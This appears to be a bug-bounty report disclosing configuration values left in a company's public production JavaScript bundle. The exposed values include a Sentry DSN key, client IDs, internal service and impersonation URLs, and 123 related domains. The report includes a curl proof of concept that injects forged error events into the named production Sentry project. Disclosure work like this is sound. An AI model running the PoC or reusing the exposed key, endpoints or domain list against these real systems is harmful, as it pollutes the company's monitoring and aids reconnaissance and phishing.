# Report 85: Production Environment Variable Disclosure in CT Frontend JS Bundle

## Summary
The publicly accessible production CT frontend JavaScript bundle (`main-CKcUDCIe.js`) contains hard-coded `VITE_*` environment variables exposing a Sentry DSN (production error monitoring credential), Keycloak client ID, 123 Keycloak-enabled realm domains (the full multi-domain business portfolio), all internal service base URLs, and an internal portal/account ID. The Sentry DSN is particularly sensitive as it allows unauthenticated parties to inject fake error events into the production monitoring infrastructure.

## Affected Asset
- **Asset**: `ct-frontend.corporatetools.com` / `corporatetools.com`
- **JS Bundle**: `https://ct-frontend.corporatetools.com/builds/2.56.109/23e47ba100ef2cec22748193acc8008ce96e10b3/assets/main-CKcUDCIe.js`
- **Scope**: In-scope (corporatetools.com)

## Extracted Configuration

### Sensitive Credentials

| Variable | Value | Sensitivity |
|----------|-------|-------------|
| `VITE_SENTRY_DSN` | `https://19ecbe5465046189617cfe92bbf62d3d@o209361.ingest.us.sentry.io/4510801568006144` | **HIGH** — Production Sentry DSN |
| `VITE_KC_CLIENT_ID` | `ctfrontend` | Medium — KC OAuth client identifier |
| `VITE_PORTAL_ID` | `606ebdf1-1b9a-4e42-86f4-453ddf4c1aa1` | Medium — Internal portal/account UUID |
| `VITE_PAYPAL_CLIENT_ID` | `AfqJAG2r2gua-4xY1kqevB2pSgFx6SdRatldM_QU-UFRkR2djQSVJhu67U-Rtz_3u_KQ3zavDkDwTvI1` | Low — PayPal client IDs are intentionally public |

### Internal Service URLs (not publicly documented)
```
VITE_IAM_SERVICE_DOMAIN:          https://iam.corporatetools.com
VITE_CHATBOT_AGENT_RUNTIME_URL:   https://chat-agent.corporatetools.com
VITE_COMMS_API_URL:               https://comms.corporatetools.com
VITE_COMMS_API_WS_URL:            wss://comms.corporatetools.com/cable
VITE_EMBED_SERVICE_URL:           https://embed.securepay.onlineaccount-payments.com
VITE_INDUSTRY_INSIGHTS_API_URL:   https://industry-insights-api.corporatetools.com
VITE_LEGAL_API_URL:               https://legal-api.corporatetools.com
VITE_LIVECHAT_SESSION_URL:        https://v2-workflows-public.corporatetools.com
VITE_LIVECHAT_WS_URL:             wss://v2-workflows-public.corporatetools.com
VITE_MATOMO_HOST_URL:             https://matomo.corporatetools.com
VITE_MONITORING_URL:              https://monitoring-api.corporatetools.com
VITE_SITEBUILDER_URL:             https://builder.corporatetools.com
VITE_STAGELINE_API_URL:           https://stageline-api.corporatetools.com/
VITE_KC_ROUTE:                    https://id.corporatetools.com/auth
VITE_KC_IMPERSONATION_ORIGIN:     https://oauth.at.two.onlineaccount.net
```

### 123 Keycloak-Enabled Realm Domains (complete NWRA business domain portfolio)
The bundle contains a semicolon-separated list of 123 domains for which KC authentication is enabled. This discloses the full suite of regional registered-agent websites operated by Northwest Registered Agent:

```
17thandcentral.com, 49dollaridahoregisteredagent.com, 49dollarmontanaregisteredagent.com,
abestregisteredagent.com, activefilings.com, alabamaregisteredagent.com,
alaskaregisteredagent.com, aregisteredagent.com, arizonaregisteredagent.com,
arizonastatutoryagent.net, arkansasregisteredagent.com, awesomewyomingregisteredagent.com,
beneficialowner.com, bestdelawareregisteredagents.com, bestwyomingregisteredagent.com,
cacorporateagents.com, california-registered-agent.net, californiaagentforserviceofprocess.com,
californiaregisteredagent.com, californiaregisteredagent.net, californiaregisteredagents.net,
cheapestdelawareregisteredagent.com, coloradollcs.com, coloradoregisteredagent.com,
commercialregisteredagent.com, connecticutregisteredagent.com, corporationregisteredagent.com,
cowboyhosting.com, dashincorporators.com, delawareregisteredagent.com,
delawareregisteredagentservice.com, domainregistry.com, filingsmadeeasy.com, fincenfiling.com,
floridaregisteredagent.com, floridaregisteredagent.net, form-a-corp.com, formed.com,
georgiaregisteredagent.com, hawaiiregisteredagent.com, hiatti.com, idahoregisteredagent.com,
illinoisregisteredagent.net, incorporate.me, incorporatefast.com, indianaregisteredagent.com,
iowaregisteredagent.com, kansasregisteredagent.com, kentuckyregisteredagent.com,
lawoncall.com, lawyeragents.com, legalregisteredagentservices.com, llc-registeredagent.com,
llcguardian.com, louisianaregisteredagent.com, maineregisteredagent.com,
marylandregisteredagent.com, marylandresidentagent.com, massachusettsregisteredagent.com,
michiganregisteredagent.com, minnesotaregisteredagent.com, mississippiregisteredagent.com,
missouriregisteredagent.com, montanaregisteredagent.net, nationalregisteredagentservice.com,
nebraskaregisteredagent.com, nevadaresidentagent.com, newhampshireregisteredagent.com,
newjerseyregisteredagent.com, newmexicollcs.com, newmexicoregisteredagent.com,
newyorkllcs.com, newyorkregisteredagent.com, northcarolinaregisteredagent.net,
northdakotaregisteredagent.com, northdakotaregisteredagent.net, northwestregisteredagent.com,
offices.com, ohioregisteredagent.com, ohiostatutoryagent.com, oklahomaregisteredagent.com,
oregonllcs.com, oregonregisteredagent.com, pacommercialregisteredofficeprovider.com,
pennsylvaniaregisteredagent.com, processagent.com, radregisteredagents.com,
registered-agent.net, registeredagentoffice.com, registeredagentservice.net, residentagent.net,
rhodeislandregisteredagent.com, rockymountainregisteredagent.com, rvmail.com, sasquatchmail.com,
southcarolinaregisteredagent.com, southdakotaregisteredagent.com, speedy-incorporation.com,
statutoryagent.com, tennesseeregisteredagent.com, texasregisteredagent.com,
texasregisteredagent.net, texasregisteredagents.com, texasvirtualoffice.com,
utahregisteredagent.com, varegisteredagent.com, vermontregisteredagent.com,
virginia-registeredagent.net, virginiaregisteredagent.com, virtualofficegeorgia.com, voip.com,
washingtonbusinesslicense.com, washingtondcregisteredagent.com, washingtonllcs.com,
washingtonregisteredagent.com, washingtonregisteredagent.io, washingtonregisteredagent.net,
westvirginiaregisteredagent.com, wisconsinregisteredagent.net, wyomingagents.com,
wyomingmailforwarding.com, wyomingregisteredagent.com, wyregisteredagent.net
```

## Proof of Concept — Sentry DSN Exploitation

The Sentry DSN exposed allows anyone to submit error events to the production monitoring project without authentication:

```bash
# Injecting a fake error event into the production Sentry project
curl -X POST \
  "https://o209361.ingest.us.sentry.io/api/4510801568006144/store/" \
  -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=19ecbe5465046189617cfe92bbf62d3d" \
  -H "Content-Type: application/json" \
  -d '{
    "event_id": "a94ae32be2584a0eb60a2fb2c1234567",
    "timestamp": "2026-12-10T05:00:00.000Z",
    "platform": "javascript",
    "exception": {
      "values": [{
        "type": "Error",
        "value": "Injected fake error — attacker can flood error monitoring",
        "stacktrace": {"frames": [{"filename": "/attacker.js", "function": "attack", "lineno": 1}]}
      }]
    },
    "level": "error",
    "logger": "javascript",
    "release": "2.56.109"
  }'
```

**Note**: This PoC is provided to demonstrate exploitability. The DSN was not used to inject any events into the production system during this testing.

## Impact

1. **Sentry DSN injection**: Attacker can inject arbitrary fake errors/exceptions into the production monitoring system, causing:
   - Alert fatigue and noise that masks real security events
   - Incorrect diagnoses of non-existent bugs
   - Potential DoS of the monitoring pipeline if events are sent in bulk
   - Disclosure of Sentry organization ID (`o209361`) and project ID (`4510801568006144`) for further enumeration

2. **Internal architecture disclosure**: Combined with report 84, the full technology stack and internal service mesh is now documented (IAM service, AI agent runtime, comms WebSocket service, monitoring API, legal API, stageline CRM, embed payment service, KC OAuth configuration)

3. **KC realm list**: 123 domain names operated by NWRA are disclosed. This:
   - Facilitates social engineering and phishing against customers on these domains
   - Reveals the full scope of the KC impersonation system (`oauth.at.two.onlineaccount.net`)
   - Identifies potential targets for subdomain takeover chains that exploit the CORS wildcard (reports 60, 63, 76, 78, 80, 81)

4. **KC impersonation endpoint**: `oauth.at.two.onlineaccount.net` is an undisclosed endpoint used for admin impersonation token exchange. Its existence and URL structure are disclosed.

## CVSS Score
**6.5 (Medium)** — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N

(Confidentiality impact for internal architecture/realm disclosure; Integrity impact for Sentry event injection)

## Remediation
1. **Rotate the Sentry DSN immediately** — invalidate the current key and issue a new one; do not embed it in client-side code
2. Move all sensitive configuration (DSN, client IDs, internal URLs) to a server-side configuration endpoint that returns only what the authenticated session needs
3. Use build-time code splitting so internal service URLs are loaded only by the authenticated portions of the app
4. Consider Content Security Policy reporting via a non-secret endpoint rather than embedding the Sentry DSN in the bundle
5. Audit all 123 KC realm domains for security posture, as they all share the same KC auth infrastructure
